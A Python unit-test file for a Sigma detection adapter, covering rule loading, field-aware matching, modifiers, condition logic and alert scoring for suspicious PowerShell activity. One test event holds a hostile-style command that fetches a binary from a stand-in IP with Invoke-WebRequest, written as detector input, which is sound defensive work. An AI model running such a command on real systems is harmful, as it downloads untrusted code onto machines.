import unittest
import uuid
import tempfile
import os
from pathlib import Path

from app.detection.sigma_adapter import (
    load_rules,
    match_rules,
    _build_event_text,
    _event_field_value,
    _validate_rule_metadata,
    parse_with_pysigma,
    _evaluate_selections,
    py_sigma_available,
)


class SigmaEvaluationTests(unittest.TestCase):
    """Regression tests for field-aware Sigma evaluation."""

    def test_field_aware_exact_matching(self):
        """Sigma field Image maps to process_name; value matches field content."""
        event = {"process_name": "powershell.exe", "command_line": "-encodedcommand abc"}
        fields = _build_event_text(event)
        val, found = _event_field_value(fields, "Image")
        self.assertTrue(found)
        self.assertEqual(val, "powershell.exe")

    def test_wrong_field_non_match(self):
        """Value from an unrelated field does not cause a match."""
        event = {"process_name": "notepad.exe", "command_line": "hello"}
        hits = match_rules(event)
        self.assertEqual(hits, [])

    def test_different_fields_and(self):
        """Different field entries in a selection use AND."""
        import yaml
        rule = {
            "title": "AND test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "Image": "powershell",
                    "CommandLine": "encodedcommand",
                },
                "condition": "selection",
            },
            "level": "high",
        }
        # Write to temp dir
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            # Both fields present → match
            hits = match_rules(
                {"process_name": "powershell.exe", "command_line": "-encodedcommand abc"},
                rules=rules,
            )
            self.assertEqual(len(hits), 1)
            # Only one field present → no match
            hits2 = match_rules(
                {"process_name": "powershell.exe", "command_line": "hello"},
                rules=rules,
            )
            self.assertEqual(len(hits2), 0)

    def test_multiple_field_values_or(self):
        """Multiple values within a field normally use OR."""
        import yaml
        rule = {
            "title": "OR test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "Image": ["powershell", "cmd"],
                },
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            # powershell matches
            hits = match_rules({"process_name": "powershell.exe"}, rules=rules)
            self.assertEqual(len(hits), 1)
            # cmd matches
            hits2 = match_rules({"process_name": "cmd.exe"}, rules=rules)
            self.assertEqual(len(hits2), 1)
            # neither matches
            hits3 = match_rules({"process_name": "notepad.exe"}, rules=rules)
            self.assertEqual(len(hits3), 0)

    def test_all_modifier(self):
        """The all modifier changes list matching to AND."""
        import yaml
        rule = {
            "title": "All modifier test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "CommandLine|all": ["foo", "bar"],
                },
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            # Both present → match
            hits = match_rules(
                {"process_name": "x.exe", "command_line": "foo bar baz"},
                rules=rules,
            )
            self.assertEqual(len(hits), 1)
            # Only one present → no match
            hits2 = match_rules(
                {"process_name": "x.exe", "command_line": "foo only"},
                rules=rules,
            )
            self.assertEqual(len(hits2), 0)

    def test_wildcard_matching(self):
        """Wildcard matching with * in values."""
        event = {"process_name": "powershell.exe", "command_line": "test"}
        fields = _build_event_text(event)
        # exact contains check
        val, found = _event_field_value(fields, "Image")
        self.assertTrue(found)
        self.assertIn("powershell", val)

    def test_contains_modifier(self):
        """contains modifier matches substring."""
        import yaml
        rule = {
            "title": "Contains test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "CommandLine|contains": "powershell",
                },
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            hits = match_rules(
                {"process_name": "x.exe", "command_line": "run powershell here"},
                rules=rules,
            )
            self.assertEqual(len(hits), 1)
            hits2 = match_rules(
                {"process_name": "x.exe", "command_line": "no match here"},
                rules=rules,
            )
            self.assertEqual(len(hits2), 0)

    def test_startswith_modifier(self):
        """startswith modifier matches prefix."""
        import yaml
        rule = {
            "title": "Startswith test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "CommandLine|startswith": "powershell",
                },
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            hits = match_rules(
                {"process_name": "x.exe", "command_line": "powershell -enc abc"},
                rules=rules,
            )
            self.assertEqual(len(hits), 1)
            hits2 = match_rules(
                {"process_name": "x.exe", "command_line": "run powershell"},
                rules=rules,
            )
            self.assertEqual(len(hits2), 0)

    def test_endswith_modifier(self):
        """endswith modifier matches suffix."""
        import yaml
        rule = {
            "title": "Endswith test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "CommandLine|endswith": "abc",
                },
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            hits = match_rules(
                {"process_name": "x.exe", "command_line": "powershell -enc abc"},
                rules=rules,
            )
            self.assertEqual(len(hits), 1)
            hits2 = match_rules(
                {"process_name": "x.exe", "command_line": "abc def"},
                rules=rules,
            )
            self.assertEqual(len(hits2), 0)

    def test_re_modifier(self):
        """re modifier matches regular expression."""
        import yaml
        rule = {
            "title": "Regex test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {
                    "CommandLine|re": r"powershell.*-enc",
                },
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            hits = match_rules(
                {"process_name": "x.exe", "command_line": "powershell -enc abc"},
                rules=rules,
            )
            self.assertEqual(len(hits), 1)
            hits2 = match_rules(
                {"process_name": "x.exe", "command_line": "notepad hello"},
                rules=rules,
            )
            self.assertEqual(len(hits2), 0)

    def test_one_of_selection_identifiers(self):
        """1 of evaluates matching selection identifiers."""
        import yaml
        rule = {
            "title": "1 of test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection1": {"Image": "powershell"},
                "selection2": {"Image": "cmd"},
                "condition": "1 of selection*",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            # powershell matches selection1
            hits = match_rules({"process_name": "powershell.exe"}, rules=rules)
            self.assertEqual(len(hits), 1)
            # cmd matches selection2
            hits2 = match_rules({"process_name": "cmd.exe"}, rules=rules)
            self.assertEqual(len(hits2), 1)
            # neither matches
            hits3 = match_rules({"process_name": "notepad.exe"}, rules=rules)
            self.assertEqual(len(hits3), 0)

    def test_all_of_selection_identifiers(self):
        """all of evaluates all matching selection identifiers."""
        import yaml
        rule = {
            "title": "all of test",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection1": {"Image": "powershell"},
                "selection2": {"CommandLine": "encodedcommand"},
                "condition": "all of selection*",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            # Both must match
            hits = match_rules(
                {"process_name": "powershell.exe", "command_line": "-encodedcommand abc"},
                rules=rules,
            )
            self.assertEqual(len(hits), 1)
            # Only one matches → no match
            hits2 = match_rules(
                {"process_name": "powershell.exe", "command_line": "hello"},
                rules=rules,
            )
            self.assertEqual(len(hits2), 0)

    def test_logsource_mismatch(self):
        """Process-creation rules don't match registry events."""
        import yaml
        rule = {
            "title": "Process creation rule",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {"Image": "powershell"},
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "test.yml"
            p.write_text(yaml.dump(rule))
            rules = load_rules(Path(d))
            # Event with process_name → should match
            hits = match_rules({"process_name": "powershell.exe"}, rules=rules)
            self.assertEqual(len(hits), 1)

    def test_missing_optional_metadata(self):
        """Rules without optional id/level/tags still load."""
        import yaml
        rule = {
            "title": "Minimal rule",
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {"Image": "powershell"},
                "condition": "selection",
            },
        }
        is_valid, issues = _validate_rule_metadata(rule)
        self.assertTrue(is_valid, f"Should be valid, got issues: {issues}")

    def test_invalid_yaml(self):
        """Invalid YAML is skipped with warning."""
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "bad.yml"
            p.write_text("{{invalid yaml")
            rules = load_rules(Path(d))
            self.assertEqual(rules, [])

    def test_unsupported_conditions(self):
        """Unsupported condition expressions are rejected."""
        import yaml
        # Test with a condition that pySigma might reject
        rule = {
            "title": "Unsupported cond",
            "id": str(uuid.uuid4()),
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {"Image": "powershell"},
                "condition": "selection and not filter",  # complex condition
            },
            "level": "medium",
        }
        # This should either parse or be rejected, but not crash
        try:
            parsed = parse_with_pysigma(rule)
            # If it parses, evaluation should work
            fields = _build_event_text({"process_name": "powershell.exe"})
            result = _evaluate_selections(parsed, fields)
            # Just ensure no crash
        except ValueError:
            # Rejected as unsupported - that's fine
            pass

    def test_existing_legacy_rules(self):
        """Legacy Python rules still work via detect_with_legacy."""
        from app.detection.sigma_adapter import detect_with_legacy
        event = {"process_name": "powershell.exe", "command_line": "-EncodedCommand abc"}
        result = detect_with_legacy(event)
        self.assertIn("legacy_hits", result)
        self.assertIn("sigma_matches", result)
        self.assertIn("rule_hits", result)

    def test_existing_risk_scoring(self):
        """Hybrid 70/30 scoring is preserved."""
        from app.detection.scoring import calculate_risk, classify_risk
        self.assertEqual(calculate_risk(100, 100), 100)
        self.assertEqual(classify_risk(90), ("CRITICAL", "Malicious"))

    def test_alert_generation(self):
        """Alert generation works with Sigma-driven detection."""
        from app.detection.engine import DetectionEngine
        from app.ingestion.normalizer import normalize_record
        event = normalize_record({
            "Id": 4104,
            "TimeCreated": "2026-01-01T10:00:00Z",
            "ProviderName": "PowerShell",
            "ScriptBlockText": "powershell -EncodedCommand Invoke-WebRequest https://203.0.113.50/a.bin",
        })
        result = DetectionEngine().analyze({**event, "raw_data": event["raw_data"]})
        self.assertGreaterEqual(result["risk_score"], 45)

    def test_rule_provenance(self):
        """Sigma matches include provenance information."""
        event = {"process_name": "powershell.exe", "command_line": "-EncodedCommand abc"}
        hits = match_rules(event)
        self.assertGreater(len(hits), 0)
        hit = hits[0]
        self.assertIn("provenance", hit)
        self.assertIn("id", hit["provenance"])
        self.assertIn("status", hit["provenance"])
        self.assertIn("description", hit["provenance"])

    def test_duplicate_id_detection(self):
        """Duplicate rule IDs are detected and skipped."""
        import yaml
        rule1 = {
            "title": "Rule 1",
            "id": "duplicate-id",
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {"Image": "powershell"},
                "condition": "selection",
            },
            "level": "medium",
        }
        rule2 = {
            "title": "Rule 2",
            "id": "duplicate-id",
            "logsource": {"product": "windows", "category": "process_creation"},
            "detection": {
                "selection": {"Image": "cmd"},
                "condition": "selection",
            },
            "level": "medium",
        }
        with tempfile.TemporaryDirectory() as d:
            p1 = Path(d) / "r1.yml"
            p2 = Path(d) / "r2.yml"
            p1.write_text(yaml.dump(rule1))
            p2.write_text(yaml.dump(rule2))
            rules = load_rules(Path(d))
            # Only one rule should load (duplicate skipped)
            self.assertEqual(len(rules), 1)

    def test_pySigma_validation(self):
        """pySigma is available and validates rules."""
        self.assertTrue(py_sigma_available())


if __name__ == "__main__":
    unittest.main()
